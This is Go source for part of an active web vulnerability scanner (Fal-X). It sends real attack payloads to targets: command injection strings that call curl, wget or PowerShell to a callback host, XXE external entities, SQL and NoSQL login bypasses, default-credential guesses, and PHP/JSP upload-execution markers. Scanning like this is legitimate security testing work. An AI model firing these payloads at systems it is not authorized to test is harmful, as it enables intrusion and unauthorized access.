package native

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/BhargavPalan/Fal-X/internal/graph"
	"github.com/BhargavPalan/Fal-X/internal/sources"
)

// recordWebFinding emits a finding together with its exposure class, the
// evidence that confirmed it and, where known, a copy-paste curl command. The
// evidence and reproduction facts are keyed by the finding value so run output
// can attach them to the exact finding.
func recordWebFinding(sink sources.Sink, target graph.Ref, finding, exposure, evidence, repro string, confidence float64) {
	sink.Fact(target, "finding", finding, confidence)
	if exposure != "" {
		sink.Fact(target, "exposure", exposure, confidence)
	}
	if evidence != "" {
		sink.Fact(target, "evidence", finding+" | "+evidence, confidence)
	}
	if repro != "" {
		sink.Fact(target, "reproduction", finding+" | "+repro, confidence)
	}
	raw, err := json.Marshal(map[string]string{
		"finding": finding, "exposure": exposure, "evidence": evidence,
		"reproduction": repro, "recorded_at": time.Now().UTC().Format(time.RFC3339),
	})
	if err == nil {
		sink.Fact(target, "evidence_json", string(raw), confidence)
	}
}

// extraSeen returns true the first time key is seen on this WebVuln instance,
// so per-endpoint checks (login brute force, uploads, XXE) do not repeat across
// every page that links the same endpoint.
func (w *WebVuln) extraOnce(key string) bool {
	w.extraMu.Lock()
	defer w.extraMu.Unlock()
	if w.extraSeen == nil {
		w.extraSeen = map[string]bool{}
	}
	if w.extraSeen[key] {
		return false
	}
	w.extraSeen[key] = true
	return true
}

var (
	xmlPathRe      = regexp.MustCompile(`(?i)(xml|soap|rss|feed|import|upload)`)
	cmdParamNames  = regexp.MustCompile(`(?i)^(cmd|command|exec|execute|ip|host|hostname|address|domain|target|ping|lookup|query|shell)$`)
	cmdPathNames   = regexp.MustCompile(`(?i)(exec|command|ping|shell|cmd|dns|lookup|traceroute)`)
	lockoutRe      = regexp.MustCompile(`(?i)(too many|locked|lockout|try again later|rate.?limit|captcha|temporarily blocked)`)
	loginSuccessRe = regexp.MustCompile(`(?i)(log\s*out|sign\s*out|signout|dashboard|welcome|my account|profile|logout)`)
)

// checkSSTI injects common template arithmetic expressions and confirms the
// server evaluated them by looking for the unique product 1337*7 = 9359.
func (w *WebVuln) checkSSTI(ctx context.Context, u *url.URL, name string, baseBody []byte, baseType string, sink sources.Sink, self graph.Ref) bool {
	if baseType != "" && !isHTML(baseType) && !strings.Contains(baseType, "json") && !strings.Contains(baseType, "xml") && !strings.Contains(baseType, "text/plain") {
		return false
	}
	const want = "9359"
	if strings.Contains(string(baseBody), want) {
		return false
	}
	for _, payload := range []string{
		"falx{{1337*7}}",
		"falx${1337*7}",
		"falx<%= 1337*7 %>",
		"falx#{1337*7}",
	} {
		probeURL := withParam(u, name, payload)
		body, status, _, ok := w.get(ctx, probeURL)
		if ok && status >= 200 && status < 500 && strings.Contains(string(body), want) {
			recordWebFinding(sink, self, "high ssti "+name, "ssti",
				"payload "+payload+" rendered arithmetic result "+want+" at "+probeURL,
				"curl -sSk '"+probeURL+"'", 0.85)
			return true
		}
	}
	return false
}

// checkCRLF injects a CRLF sequence into a query parameter and confirms header
// injection when the marker header appears on the response.
func (w *WebVuln) checkCRLF(ctx context.Context, u *url.URL, name string, sink sources.Sink, self graph.Ref) bool {
	nonce := randomNonce()[:10]
	payload := "falx\r\nX-Falx-Marker: " + nonce
	probeURL := withParam(u, name, payload)
	_, _, hdr, ok := w.getHeaders(ctx, probeURL)
	if ok && hdr.Get("X-Falx-Marker") == nonce {
		recordWebFinding(sink, self, "medium crlf-injection "+name, "crlf_injection",
			"injected header X-Falx-Marker: "+nonce+" was reflected in the response at "+probeURL,
			"curl -sSk -D - '"+probeURL+"'", 0.8)
		return true
	}
	return false
}

// checkBlindCommandGET uses the callback listener to confirm blind OS command
// injection in query parameters whose names or path suggest command execution.
func (w *WebVuln) checkBlindCommandGET(ctx context.Context, u *url.URL, name string, sink sources.Sink, self graph.Ref) bool {
	if !cmdParamNames.MatchString(name) && !cmdPathNames.MatchString(u.Path) {
		return false
	}
	return w.probeBlindCommand(ctx, sink, self, func(payload string) (int, bool) {
		_, status, _, ok := w.get(ctx, withParam(u, name, payload))
		if ok && status > 0 && status < 500 {
			return status, true
		}
		return status, ok
	}, "GET "+withParam(u, name, "PAYLOAD"), name)
}

func (w *WebVuln) probeBlindCommand(ctx context.Context, sink sources.Sink, self graph.Ref, send func(callback string) (int, bool), requestDesc, field string) bool {
	payloads := []func(cb string) string{
		func(cb string) string { return "127.0.0.1;curl -s " + cb },
		func(cb string) string {
			return `127.0.0.1 & powershell -NoProfile -Command "iwr -UseBasicParsing ` + cb + `"`
		},
		func(cb string) string { return "|wget -qO- " + cb + "|" },
	}
	for _, mk := range payloads {
		callback, wait, cleanup, ok := startSSRFProbe(requestDesc)
		if !ok {
			return false
		}
		payload := mk(callback)
		_, sent := send(payload)
		hit := sent && wait(ctx)
		cleanup()
		if hit {
			recordWebFinding(sink, self, "high os-command-injection-blind "+field, "os_command_injection",
				"payload "+payload+" triggered a callback to "+callback,
				"curl -sSk '"+requestDesc+"' (payload "+payload+")", 0.85)
			return true
		}
	}
	return false
}

func headerReflectionEvidence(header, nonce, where string, hdr http.Header) string {
	cache := hdr.Get("X-Cache")
	if cache == "" {
		cache = hdr.Get("CF-Cache-Status")
	}
	if cache == "" {
		cache = hdr.Get("Cache-Control")
	}
	if cache == "" {
		cache = hdr.Get("Age")
	}
	return "header " + header + ": " + nonce + " was reflected in the " + where + " and the response is cacheable (" + cache + ")"
}

// checkXXE posts XML containing an external entity to XML-like endpoints and
// confirms out-of-band entity resolution with the callback listener.
func (w *WebVuln) checkXXE(ctx context.Context, u *url.URL, baseBody []byte, sink sources.Sink, self graph.Ref) bool {
	if !xmlPathRe.MatchString(u.Path) {
		names := ""
		for name := range u.Query() {
			names += name + " "
		}
		lowerBody := strings.ToLower(string(baseBody))
		if !strings.Contains(lowerBody, "application/xml") && !strings.Contains(lowerBody, "text/xml") &&
			!strings.Contains(strings.ToLower(names), "xml") && !strings.Contains(strings.ToLower(names), "soap") {
			return false
		}
	}
	if !w.extraOnce("xxe:" + u.String()) {
		return false
	}
	callback, wait, cleanup, ok := startSSRFProbe(u.String())
	if !ok {
		return false
	}
	defer cleanup()
	payloads := []string{
		`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "` + callback + `">]><r>&xxe;</r>`,
		`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % xxe SYSTEM "` + callback + `"> %xxe;]><r>falx</r>`,
	}
	for _, payload := range payloads {
		_, _, _, _, _ = w.postRaw(ctx, u.String(), "application/xml", []byte(payload))
		if wait(ctx) {
			recordWebFinding(sink, self, "high xxe", "xxe",
				"XML with external entity to "+callback+" resolved by the server at "+u.String(),
				"curl -sSk -X POST -H 'Content-Type: application/xml' --data-binary '"+strings.ReplaceAll(payload, "'", `'"'"'`)+"' '"+u.String()+"'", 0.85)
			return true
		}
	}
	return false
}

// checkXXEAction runs the same XML callback test against a form action that
// looks XML/SOAP-capable.
func (w *WebVuln) checkXXEAction(ctx context.Context, action string, sink sources.Sink, self graph.Ref) bool {
	au, err := url.Parse(action)
	if err != nil || !xmlPathRe.MatchString(au.Path) {
		return false
	}
	if !w.extraOnce("xxe:" + action) {
		return false
	}
	callback, wait, cleanup, ok := startSSRFProbe(action)
	if !ok {
		return false
	}
	defer cleanup()
	payload := `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "` + callback + `">]><r>&xxe;</r>`
	_, _, _, _, _ = w.postRaw(ctx, action, "application/xml", []byte(payload))
	if wait(ctx) {
		recordWebFinding(sink, self, "high xxe", "xxe",
			"XML external entity to "+callback+" resolved at "+action,
			"curl -sSk -X POST -H 'Content-Type: application/xml' --data-binary '"+payload+"' '"+action+"'", 0.85)
		return true
	}
	return false
}

// postRaw sends a request with an arbitrary content type and body through the
// probe client (so it never follows redirects and carries session auth when the
// context is the run's).
func (w *WebVuln) postRaw(ctx context.Context, rawURL, contentType string, body []byte) ([]byte, int, string, http.Header, bool) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, rawURL, bytes.NewReader(body))
	if err != nil {
		return nil, 0, "", nil, false
	}
	req.Header.Set("User-Agent", "fal-x")
	req.Header.Set("Content-Type", contentType)
	resp, err := w.Client.Do(req)
	if err != nil {
		return nil, 0, "", nil, false
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, maxVulnBody))
	return respBody, resp.StatusCode, strings.ToLower(resp.Header.Get("Content-Type")), resp.Header, true
}

var (
	rfiParams    = map[string]bool{"file": true, "filename": true, "page": true, "include": true, "template": true, "load": true, "doc": true, "document": true, "download": true, "path": true}
	ldapErrSigs  = []string{"ldapexception", "javax.naming", "invalid dn", "ldap: error", "ldap_search", "ldap_bind", "namingexception"}
	xpathErrSigs = []string{"xpathexception", "xpath syntax error", "system.xml.xpath", "invalid xpath", "xpath expression", "msxml2.domdocument"}
	deserMarkers = []struct{ name, marker string }{
		{"java-serialized", "rO0AB"},
		{"java-serialized-hex", "aced0005"},
		{"ruby-yaml", "--- !ruby/object"},
		{"dotnet-binaryformatter", "AAEAAAD/////"},
	}
)

// checkRFI proves remote file inclusion with the callback listener when a
// file/page/include-style parameter causes the server to fetch an attacker URL.
func (w *WebVuln) checkRFI(ctx context.Context, u *url.URL, name string, sink sources.Sink, self graph.Ref) bool {
	callback, wait, cleanup, ok := startSSRFProbe(u.String())
	if !ok {
		return false
	}
	defer cleanup()
	probeURL := withParam(u, name, callback)
	_, status, _, ok := w.get(ctx, probeURL)
	if !ok || status == 0 || status >= 500 {
		return false
	}
	if !wait(ctx) {
		return false
	}
	recordWebFinding(sink, self, "high rfi "+name, "rfi",
		"GET "+probeURL+" caused the server to fetch "+callback,
		"curl -sSk '"+probeURL+"'", 0.85)
	return true
}

// checkLDAPXPath sends LDAP and XPath metacharacter payloads and reports only
// when the response contains a database/parser error specific to that language.
func (w *WebVuln) checkLDAPXPath(ctx context.Context, u *url.URL, name string, sink sources.Sink, self graph.Ref) bool {
	payloads := []string{"*)(uid=*))(|(uid=*", "falx' or '1'='1"}
	for _, payload := range payloads {
		probeURL := withParam(u, name, payload)
		body, status, _, ok := w.get(ctx, probeURL)
		if !ok || status == 0 {
			continue
		}
		lower := strings.ToLower(string(body))
		for _, sig := range ldapErrSigs {
			if strings.Contains(lower, sig) {
				recordWebFinding(sink, self, "high ldap-injection "+name, "ldap_injection",
					"payload "+payload+" produced LDAP error signature "+strconvQuote(sig),
					"curl -sSk '"+probeURL+"'", 0.85)
				return true
			}
		}
		for _, sig := range xpathErrSigs {
			if strings.Contains(lower, sig) {
				recordWebFinding(sink, self, "high xpath-injection "+name, "xpath_injection",
					"payload "+payload+" produced XPath error signature "+strconvQuote(sig),
					"curl -sSk '"+probeURL+"'", 0.85)
				return true
			}
		}
	}
	return false
}

// checkDeserializationMarkers reports serialized object markers found in a
// response body (passive, no extra request).
func (w *WebVuln) checkDeserializationMarkers(key string, body []byte, sink sources.Sink, self graph.Ref) {
	if !w.extraOnce("deser:" + key) {
		return
	}
	text := string(body)
	for _, m := range deserMarkers {
		if strings.Contains(text, m.marker) {
			recordWebFinding(sink, self, "medium insecure-deserialization "+m.name, "deserialization_like",
				"response contains the "+m.name+" serialized object marker "+m.marker,
				"curl -sSk '"+key+"'", 0.7)
			return
		}
	}
}

// checkExcessiveDataExposure reports sensitive JSON fields returned by an API
// endpoint, such as password hashes, secrets or card data.
func (w *WebVuln) checkExcessiveDataExposure(rawURL, baseType string, baseBody []byte, baseStatus int, sink sources.Sink, self graph.Ref) {
	if baseStatus < 200 || baseStatus >= 300 {
		return
	}
	trimmed := strings.TrimSpace(string(baseBody))
	isJSON := strings.Contains(baseType, "json") || strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[")
	if !isJSON {
		return
	}
	u, err := url.Parse(rawURL)
	if err != nil || jsonAuthPathRe.MatchString(u.Path) || authPagePathRe.MatchString(u.Path) {
		return
	}
	if !w.extraOnce("pii:" + rawURL) {
		return
	}
	lower := strings.ToLower(trimmed)
	for _, key := range []string{"password_hash", "passwordhash", "private_key", "ssn", "credit_card", "card_number", "cvv", "api_key", "secret"} {
		if strings.Contains(lower, `"`+key+`"`) {
			recordWebFinding(sink, self, "medium sensitive-data-exposure "+key, "sensitive_data_exposure",
				"JSON response exposes field "+key,
				"curl -sSk '"+rawURL+"'", 0.75)
			return
		}
	}
}

type loginFormSpec struct {
	action    string
	values    url.Values
	userField string
	passField string
}

// parseLoginForms extracts password-bearing forms from a page, preserving
// hidden fields (CSRF tokens) and detecting the username/password field names.
func parseLoginForms(body []byte, page *url.URL) []loginFormSpec {
	var out []loginFormSpec
	for _, m := range htmlFormRe.FindAllSubmatch(body, -1) {
		attrs, inner := string(m[1]), string(m[2])
		method := strings.ToLower(strings.TrimSpace(htmlAttr(attrs, "method")))
		if method != "" && method != "post" {
			continue
		}
		target := *page
		if action := strings.TrimSpace(htmlAttr(attrs, "action")); action != "" {
			ref, err := url.Parse(action)
			if err != nil {
				continue
			}
			target = *page.ResolveReference(ref)
		}
		if (target.Scheme != "http" && target.Scheme != "https") || sources.IsLogoutURL(target.String()) {
			continue
		}
		values := url.Values{}
		passField, userField := "", ""
		for _, tag := range htmlInputRe.FindAllString(string(inner), -1) {
			typ := strings.ToLower(htmlAttr(tag, "type"))
			name := strings.TrimSpace(htmlAttr(tag, "name"))
			val := htmlAttr(tag, "value")
			if name == "" {
				continue
			}
			switch typ {
			case "password":
				if passField == "" {
					passField = name
				}
			case "text", "email", "tel", "":
				if userField == "" {
					userField = name
				}
				if !values.Has(name) {
					if val == "" {
						val = "test"
					}
					values.Set(name, val)
				}
			case "hidden":
				if !values.Has(name) {
					values.Set(name, val)
				}
			case "submit", "image":
				if !values.Has(name) {
					if val == "" {
						val = "Submit"
					}
					values.Set(name, val)
				}
			case "checkbox", "radio":
				if strings.Contains(strings.ToLower(tag), "checked") {
					if val == "" {
						val = "on"
					}
					values.Set(name, val)
				}
			}
		}
		if passField == "" || userField == "" {
			continue
		}
		// Prefer explicitly named username/email fields when a form has several
		// text inputs (for example a search box before the login fields).
		for _, tag := range htmlInputRe.FindAllString(string(inner), -1) {
			typ := strings.ToLower(htmlAttr(tag, "type"))
			name := strings.TrimSpace(htmlAttr(tag, "name"))
			if (typ == "text" || typ == "email" || typ == "") && strings.Contains(strings.ToLower(name), "user") ||
				(typ == "text" || typ == "email" || typ == "") && strings.Contains(strings.ToLower(name), "email") ||
				(typ == "text" || typ == "email" || typ == "") && strings.Contains(strings.ToLower(name), "login") {
				userField = name
				break
			}
		}
		out = append(out, loginFormSpec{action: target.String(), values: values, userField: userField, passField: passField})
	}
	return out
}

var defaultCredList = [][2]string{
	{"admin", "admin"}, {"admin", "password"}, {"admin", "admin123"},
}

// checkDefaultCredentials probes detected login forms for SQLi and NoSQL login
// bypasses and then a tiny bounded list of default credentials, stopping
// immediately on lockout or rate-limit signs.
func (w *WebVuln) checkDefaultCredentials(ctx context.Context, page *url.URL, body []byte, sink sources.Sink, self graph.Ref) {
	if strings.Contains(strings.ToLower(string(body)), "captcha") {
		return
	}
	for i, form := range parseLoginForms(body, page) {
		if i >= 2 {
			break
		}
		if !w.extraOnce("creds:" + form.action) {
			continue
		}
		locked := false
		// SQL injection login bypasses.
		for _, payload := range []string{"admin'--", "' OR 1=1--"} {
			vals := cloneValues(form.values)
			vals.Set(form.userField, payload)
			vals.Set(form.passField, "x")
			respBody, status, hdr, ok := w.postLogin(form.action, vals)
			if !ok {
				continue
			}
			if loc, ok := loginLooksSuccessful(status, hdr, respBody); ok {
				recordWebFinding(sink, self, "high sql-injection "+form.userField, "sql_injection",
					"login payload "+payload+" returned a successful login response (Location "+loc+", HTTP "+strconv.Itoa(status)+")",
					"curl -sSk -i -X POST -d '"+vals.Encode()+"' '"+form.action+"'", 0.85)
				return
			}
			if lockoutRe.MatchString(string(respBody)) || status == http.StatusTooManyRequests {
				locked = true
				break
			}
		}
		if locked {
			continue
		}
		// NoSQL operator injection login bypasses.
		for _, op := range []string{"$ne", "$gt"} {
			vals := cloneValues(form.values)
			vals.Del(form.userField)
			vals.Del(form.passField)
			vals.Set(form.userField+"["+op+"]", "x")
			vals.Set(form.passField+"["+op+"]", "x")
			respBody, status, hdr, ok := w.postLogin(form.action, vals)
			if !ok {
				continue
			}
			if loc, ok := loginLooksSuccessful(status, hdr, respBody); ok {
				recordWebFinding(sink, self, "high nosql-injection "+form.userField, "nosql_injection",
					"NoSQL operator "+op+" login payload returned a successful login response (Location "+loc+", HTTP "+strconv.Itoa(status)+")",
					"curl -sSk -i -X POST -d '"+vals.Encode()+"' '"+form.action+"'", 0.85)
				return
			}
			if lockoutRe.MatchString(string(respBody)) || status == http.StatusTooManyRequests {
				locked = true
				break
			}
		}
		if locked {
			continue
		}
		for _, cred := range defaultCredList {
			vals := cloneValues(form.values)
			vals.Set(form.userField, cred[0])
			vals.Set(form.passField, cred[1])
			respBody, status, hdr, ok := w.postLogin(form.action, vals)
			if !ok {
				break
			}
			if loc, ok := loginLooksSuccessful(status, hdr, respBody); ok {
				recordWebFinding(sink, self, "high default-credentials "+cred[0]+"/"+cred[1], "default_credentials",
					"POST "+form.action+" with "+cred[0]+"/"+cred[1]+" returned a successful login response (Location "+loc+", HTTP "+strconv.Itoa(status)+")",
					"curl -sSk -i -X POST -d '"+vals.Encode()+"' '"+form.action+"'", 0.9)
				return
			}
			if lockoutRe.MatchString(string(respBody)) || status == http.StatusTooManyRequests {
				break
			}
		}
	}
}

// loginLooksSuccessful reports whether a login POST appears to have authenticated,
// returning the redirect location when one was given.
func loginLooksSuccessful(status int, hdr http.Header, body []byte) (string, bool) {
	if status >= 300 && status < 400 {
		loc := strings.ToLower(hdr.Get("Location"))
		if loc != "" && !strings.Contains(loc, "login") && !strings.Contains(loc, "signin") &&
			!strings.Contains(loc, "error") && !strings.Contains(loc, "fail") {
			return loc, true
		}
	}
	if status >= 200 && status < 300 {
		lower := strings.ToLower(string(body))
		if !hasPasswordForm(body) && loginSuccessRe.MatchString(lower) &&
			!lockoutRe.MatchString(lower) && !failureWordsRe.MatchString(lower) {
			return "", true
		}
	}
	return "", false
}

// postLogin posts form credentials with no ambient session state and never
// follows redirects.
func (w *WebVuln) postLogin(rawURL string, vals url.Values) ([]byte, int, http.Header, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, rawURL, strings.NewReader(vals.Encode()))
	if err != nil {
		return nil, 0, nil, false
	}
	req.Header.Set("User-Agent", "fal-x")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := w.Client.Do(req)
	if err != nil {
		return nil, 0, nil, false
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, maxVulnBody))
	return respBody, resp.StatusCode, resp.Header, true
}

// confirmStoredXSS re-fetches the page and the form action after a marker was
// submitted and reports when the marker persisted unescaped.
func (w *WebVuln) confirmStoredXSS(ctx context.Context, page *url.URL, action, marker string, sink sources.Sink, self graph.Ref) bool {
	targets := []string{page.String()}
	if action != "" && action != page.String() {
		targets = append(targets, action)
	}
	for _, target := range targets {
		body, status, ct, ok := w.get(ctx, target)
		if !ok || status < 200 || status >= 400 || (ct != "" && !isHTML(ct) && !strings.Contains(ct, "json") && !strings.Contains(ct, "xml")) {
			continue
		}
		if strings.Contains(string(body), marker) {
			recordWebFinding(sink, self, "high stored-xss", "stored_xss",
				"marker persisted unescaped after form submission and was served again at "+target,
				"curl -sSk '"+target+"'", 0.85)
			return true
		}
	}
	return false
}

type uploadForm struct {
	action    string
	values    url.Values
	fileField string
}

// uploadForms extracts multipart forms with a file input, skipping auth and
// sensitive state-changing forms.
func uploadForms(body []byte, page *url.URL) []uploadForm {
	var out []uploadForm
	for _, m := range htmlFormRe.FindAllSubmatch(body, -1) {
		attrs, inner := string(m[1]), string(m[2])
		if strings.ToLower(strings.TrimSpace(htmlAttr(attrs, "method"))) != "post" {
			continue
		}
		target := *page
		if action := strings.TrimSpace(htmlAttr(attrs, "action")); action != "" {
			ref, err := url.Parse(action)
			if err != nil {
				continue
			}
			target = *page.ResolveReference(ref)
		}
		if (target.Scheme != "http" && target.Scheme != "https") || authFormRe.MatchString(target.Path) || sensitiveFormRe.MatchString(target.Path) {
			continue
		}
		values := url.Values{}
		fileField := ""
		sensitive := false
		for _, tag := range htmlInputRe.FindAllString(string(inner), -1) {
			typ := strings.ToLower(htmlAttr(tag, "type"))
			name := strings.TrimSpace(htmlAttr(tag, "name"))
			val := htmlAttr(tag, "value")
			if name == "" {
				continue
			}
			if sensitiveFormRe.MatchString(name) {
				sensitive = true
			}
			switch typ {
			case "file":
				if fileField == "" {
					fileField = name
				}
			case "password":
				sensitive = true
			case "submit", "image":
				if val == "" {
					val = "Submit"
				}
				if !values.Has(name) {
					values.Set(name, val)
				}
			case "hidden", "text", "email", "checkbox", "radio":
				if !values.Has(name) {
					if val == "" {
						val = "test"
					}
					values.Set(name, val)
				}
			}
		}
		if sensitive || fileField == "" {
			continue
		}
		out = append(out, uploadForm{action: target.String(), values: values, fileField: fileField})
	}
	return out
}

// probeUploadForms uploads a harmless unique text file to detected upload forms
// and reports only when the uploaded content is confirmed retrievable.
func (w *WebVuln) probeUploadForms(ctx context.Context, page *url.URL, body []byte, sink sources.Sink, self graph.Ref) {
	for i, form := range uploadForms(body, page) {
		if i >= 2 {
			break
		}
		if !w.extraOnce("upload:" + form.action + ":" + form.fileField) {
			continue
		}
		nonce := randomNonce()[:12]
		filename := "falx-" + nonce + ".txt"
		content := "FALX_UPLOAD_" + nonce
		respBody, status, _, ok := w.multipartUpload(ctx, form, filename, content)
		if !ok || status == 0 || status == http.StatusNotFound || status == http.StatusForbidden {
			continue
		}
		uploadFinding := false
		if strings.Contains(string(respBody), content) {
			recordWebFinding(sink, self, "high unrestricted-file-upload "+form.fileField, "unrestricted_file_upload",
				"uploaded "+filename+"; server response echoed the uploaded content",
				"curl -sSk -F '"+form.fileField+"=@"+filename+"' '"+form.action+"'", 0.85)
			uploadFinding = true
		} else if where, foundBody, accessible := w.locateUploadedFile(ctx, page, form.action, filename, content); accessible {
			_ = foundBody
			recordWebFinding(sink, self, "high unrestricted-file-upload "+form.fileField, "unrestricted_file_upload",
				"uploaded "+filename+"; content was retrievable at "+where,
				"curl -sSk '"+where+"'", 0.9)
			uploadFinding = true
		}
		w.probeUploadExecution(ctx, page, form, sink, self, nonce, uploadFinding)
	}
}

// probeUploadExecution uploads harmless executable-extension files (echo-only
// markers, no command capability) and confirms server-side execution when the
// marker is served without the script source. It also reports a retrievable
// uploaded source file when no upload finding was recorded yet.
func (w *WebVuln) probeUploadExecution(ctx context.Context, page *url.URL, form uploadForm, sink sources.Sink, self graph.Ref, nonce string, uploadFinding bool) {
	marker := "FALX_EXEC_" + nonce
	templates := []struct {
		ext     string
		content string
		source  string
	}{
		{".php", `<?php echo "` + marker + `"; ?>`, "<?php"},
		{".phtml", `<?php echo "` + marker + `"; ?>`, "<?php"},
		{".jsp", `<%= "` + marker + `" %>`, "<%="},
	}
	for _, tpl := range templates {
		filename := "falx-" + nonce + tpl.ext
		_, status, _, ok := w.multipartUpload(ctx, form, filename, tpl.content)
		if !ok || status == 0 || status == http.StatusForbidden || status == http.StatusUnsupportedMediaType {
			continue
		}
		where, body, found := w.locateUploadedFile(ctx, page, form.action, filename, marker)
		if !found {
			continue
		}
		if strings.Contains(string(body), marker) && !strings.Contains(string(body), tpl.source) {
			recordWebFinding(sink, self, "critical unrestricted-file-upload-exec "+form.fileField, "unrestricted_file_upload",
				"uploaded "+filename+" and server executed it at "+where+" (echo marker returned)",
				"curl -sSk -F '"+form.fileField+"=@"+filename+"' '"+form.action+"' && curl -sSk '"+where+"'", 0.95)
			return
		}
		if !uploadFinding {
			recordWebFinding(sink, self, "high unrestricted-file-upload "+form.fileField, "unrestricted_file_upload",
				"uploaded "+filename+"; script source was retrievable at "+where+" (not executed)",
				"curl -sSk '"+where+"'", 0.85)
			uploadFinding = true
		}
	}
}

// checkHostHeaderInjection sends a unique Host / X-Forwarded-Host value and
// reports when the application reflects it into the response body or a redirect,
// which enables host-header poisoning of links and password-reset URLs.
func (w *WebVuln) checkHostHeaderInjection(ctx context.Context, u *url.URL, sink sources.Sink, self graph.Ref) {
	if !w.extraOnce("host-header:" + strings.ToLower(u.Host)) {
		return
	}
	nonce := randomNonce()[:10] + ".falx-host.example"
	modes := []struct {
		name  string
		apply func(*http.Request)
		curl  string
	}{
		{"Host", func(req *http.Request) { req.Host = nonce }, "curl -sSk -H 'Host: " + nonce + "' '" + u.String() + "'"},
		{"X-Forwarded-Host", func(req *http.Request) { req.Header.Set("X-Forwarded-Host", nonce) }, "curl -sSk -H 'X-Forwarded-Host: " + nonce + "' '" + u.String() + "'"},
	}
	for _, mode := range modes {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.String(), nil)
		if err != nil {
			return
		}
		req.Header.Set("User-Agent", "fal-x")
		mode.apply(req)
		resp, err := w.Client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, maxVulnBody))
		loc := resp.Header.Get("Location")
		cacheable := strings.Contains(strings.ToLower(resp.Header.Get("Cache-Control")), "public") ||
			strings.Contains(strings.ToLower(resp.Header.Get("Cache-Control")), "max-age") ||
			strings.TrimSpace(resp.Header.Get("X-Cache")) != "" || strings.TrimSpace(resp.Header.Get("CF-Cache-Status")) != "" ||
			strings.TrimSpace(resp.Header.Get("Age")) != "" || strings.TrimSpace(resp.Header.Get("X-Varnish")) != ""
		_ = resp.Body.Close()
		if strings.Contains(string(body), nonce) || strings.Contains(loc, nonce) {
			where := "response body"
			if strings.Contains(loc, nonce) {
				where = "redirect Location " + loc
			}
			recordWebFinding(sink, self, "medium host-header-injection "+mode.name, "host_header_injection",
				"header "+mode.name+": "+nonce+" was reflected in the "+where,
				mode.curl, 0.8)
			if cacheable {
				recordWebFinding(sink, self, "medium web-cache-poisoning "+mode.name, "cache_poisoning",
					headerReflectionEvidence(mode.name, nonce, where, resp.Header),
					mode.curl, 0.8)
			}
			return
		}
	}
}

func (w *WebVuln) multipartUpload(ctx context.Context, form uploadForm, filename, content string) ([]byte, int, string, bool) {
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	for k, vals := range form.values {
		for _, v := range vals {
			_ = mw.WriteField(k, v)
		}
	}
	fw, err := mw.CreateFormFile(form.fileField, filename)
	if err != nil {
		return nil, 0, "", false
	}
	_, _ = fw.Write([]byte(content))
	if err := mw.Close(); err != nil {
		return nil, 0, "", false
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, form.action, &buf)
	if err != nil {
		return nil, 0, "", false
	}
	req.Header.Set("User-Agent", "fal-x")
	req.Header.Set("Content-Type", mw.FormDataContentType())
	resp, err := w.Client.Do(req)
	if err != nil {
		return nil, 0, "", false
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, maxVulnBody))
	return respBody, resp.StatusCode, strings.ToLower(resp.Header.Get("Content-Type")), true
}

func (w *WebVuln) locateUploadedFile(ctx context.Context, page *url.URL, action, filename, expectation string) (string, []byte, bool) {
	au, err := url.Parse(action)
	if err != nil {
		return "", nil, false
	}
	baseDir := strings.TrimSuffix(au.Path, "/")
	if idx := strings.LastIndex(baseDir, "/"); idx >= 0 {
		baseDir = baseDir[:idx]
	} else {
		baseDir = ""
	}
	candidates := []string{
		page.Scheme + "://" + page.Host + baseDir + "/" + filename,
		page.Scheme + "://" + page.Host + "/uploads/" + filename,
		page.Scheme + "://" + page.Host + "/upload/" + filename,
		page.Scheme + "://" + page.Host + "/files/" + filename,
		page.Scheme + "://" + page.Host + "/images/" + filename,
	}
	seen := map[string]bool{}
	for _, cand := range candidates {
		if seen[cand] {
			continue
		}
		seen[cand] = true
		body, status, _, ok := w.get(ctx, cand)
		if ok && status == http.StatusOK && strings.Contains(string(body), expectation) {
			return cand, body, true
		}
	}
	return "", nil, false
}
